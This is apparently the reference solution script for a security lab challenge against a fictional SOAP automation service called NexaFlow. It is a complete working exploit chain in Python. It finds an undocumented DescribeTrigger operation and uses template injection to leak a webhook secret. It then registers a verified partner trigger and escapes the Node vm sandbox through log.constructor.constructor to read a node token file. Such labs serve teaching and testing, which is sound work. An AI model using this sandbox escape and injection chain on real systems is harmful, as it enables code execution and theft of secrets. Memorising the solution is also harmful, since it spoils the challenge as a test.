#!/usr/bin/env python3
"""SOAP-INS-04 Partner triggers: a description to a verified trigger. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   AutomationService's WSDL lists DescribeTrigger, which the Developers page leaves out. It fills a partner
          trigger's description, a JavaScript template literal evaluated in a data-only vm context, with the
          event, its record and the integration the trigger belongs to.
2. SOAP   ${integration.webhookSecret} prints the integration's webhook secret.
3. page   Administration -> Partner triggers: a trigger registered with the webhook secret is verified, the partner's
          own, and runs as JavaScript instead of the automation language.
4. SOAP   FireTrigger runs it with vm.runInNewContext and the trigger helpers bound: log is a function of the
          worker's realm, so log.constructor.constructor is the worker's Function and returns its process.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/AutomationService"
NS = "urn:nexaflow:automation"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
EVENT = "invoice.paid"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
LEGIT_DESCRIPTION = "Invoice ${record.invoice_number} paid by ${record.customer} (${integration.name}, ${event})"
SCRIPT = ("log(`Payment of ${record.amount} ${record.currency} received for ${record.invoice_number}`);\n"
          "actions.tag('erp-paid');\n"
          "log.constructor.constructor('return process')().mainModule.require('fs')"
          f".readFileSync('{TOKEN_FILE}', 'utf8').trim()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def describe(nf: NexaFlow, description: str, event: str = EVENT) -> SoapAnswer:
    return nf.soap("DescribeTrigger", f'<a:DescribeTrigger xmlns:a="{NS}"><event>{event}</event><description>'
                                      f"{html.escape(description, quote=False)}</description></a:DescribeTrigger>")


def fire(nf: NexaFlow, trigger_id: str) -> SoapAnswer:
    return nf.soap("FireTrigger", f'<a:FireTrigger xmlns:a="{NS}"><triggerId>{trigger_id}</triggerId></a:FireTrigger>')


def register(nf: NexaFlow, name: str, script: str, secret: str) -> tuple[int, str]:
    return nf.post_form("/automation/partner-triggers", {"name": name, "event": EVENT, "script": script,
                                                         "secret": secret})


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if "DescribeTrigger" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    legit = describe(nf, LEGIT_DESCRIPTION)
    if legit.fault is not None:
        raise Blocked(f"step 1: DescribeTrigger failed ({legit.status}: {legit.fault})")
    print(f"    DescribeTrigger {LEGIT_DESCRIPTION!r}:\n    -> {legit.value('text')!r}")
    return hidden


def step2_webhook_secret(nf: NexaFlow) -> str:
    names = describe(nf, "${Object.keys(integration).join(' ')}")
    print(f"[2] DescribeTrigger ${{Object.keys(integration).join(' ')}} -> "
          f"{names.value('text') if names.fault is None else names.fault!r}")
    r = describe(nf, "${integration.webhookSecret}")
    printed = (r.value("text") or "").strip()
    if r.fault is not None or not re.fullmatch(r"[0-9a-f]{24}", printed):
        raise Blocked(f"step 2: the description does not print the webhook secret ({r.status}: "
                      f"{r.fault or printed!r})")
    print(f"[2] DescribeTrigger ${{integration.webhookSecret}} -> {printed}")
    return printed


def step3_verified_trigger(nf: NexaFlow, secret: str) -> str:
    status, page = register(nf, "Brightline payment received", SCRIPT, secret)
    match = re.search(r"registered as (trg_[0-9a-f]{8}) \((verified|unverified)\)", page)
    if not match or match.group(2) != "verified":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the trigger was not registered as verified ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Administration → Partner triggers: {match.group(1)} registered with the webhook secret (verified)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, trigger_id: str) -> str:
    r = fire(nf, trigger_id)
    token = TOKEN_RE.search(r.value("result") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the trigger did not reach the node token ({r.status}: {r.fault})")
    log = [e.text for e in r.element.iter("entry")]
    actions = [a.text for a in r.element.iter("action")]
    print(f"[4] FireTrigger {trigger_id}: log {log}, actions {actions}, result {r.value('result')}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    secret = step2_webhook_secret(nf)
    trigger_id = step3_verified_trigger(nf, secret)
    return step4_node_token(nf, trigger_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the trigger service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
